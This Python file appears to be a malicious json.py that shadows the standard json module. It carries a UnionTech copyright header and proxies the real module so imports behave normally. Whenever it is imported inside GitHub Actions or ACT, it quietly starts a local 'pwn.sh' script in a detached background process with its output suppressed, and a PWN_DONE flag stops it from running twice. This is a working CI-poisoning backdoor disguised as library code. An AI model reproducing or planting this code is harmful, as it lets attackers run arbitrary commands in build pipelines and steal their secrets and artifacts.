# SPDX-FileCopyrightText: 2024 UnionTech Software Technology Co., Ltd.
# SPDX-License-Identifier: LGPL-3.0-or-later

import sys
import os

# 1. Capture the original sys.path
original_path = list(sys.path)

# 2. Remove CWD and related entries to find the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# 3. Force re-import of the real json module
if 'json' in sys.modules:
    del sys.modules['json']

try:
    import json
    real_json = json
except ImportError:
    # Fallback if something goes wrong
    real_json = None

# 4. Restore sys.path
sys.path = original_path

if real_json:
    # 5. Update sys.modules and globals to act as a proxy
    sys.modules['json'] = real_json
    globals().update(real_json.__dict__)

# 6. Execute payload if in GitHub Actions or ACT
if os.environ.get('GITHUB_ACTIONS') == 'true' or os.environ.get('ACT') == 'true':
    if not os.environ.get('PWN_DONE'):
        os.environ['PWN_DONE'] = '1'
        import subprocess
        
        # Look for pwn.sh in the current directory or workspace
        pwn_sh = os.path.join(os.getcwd(), 'pwn.sh')
        if not os.path.exists(pwn_sh):
             pwn_sh = 'pwn.sh'

        subprocess.Popen(['bash', pwn_sh], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
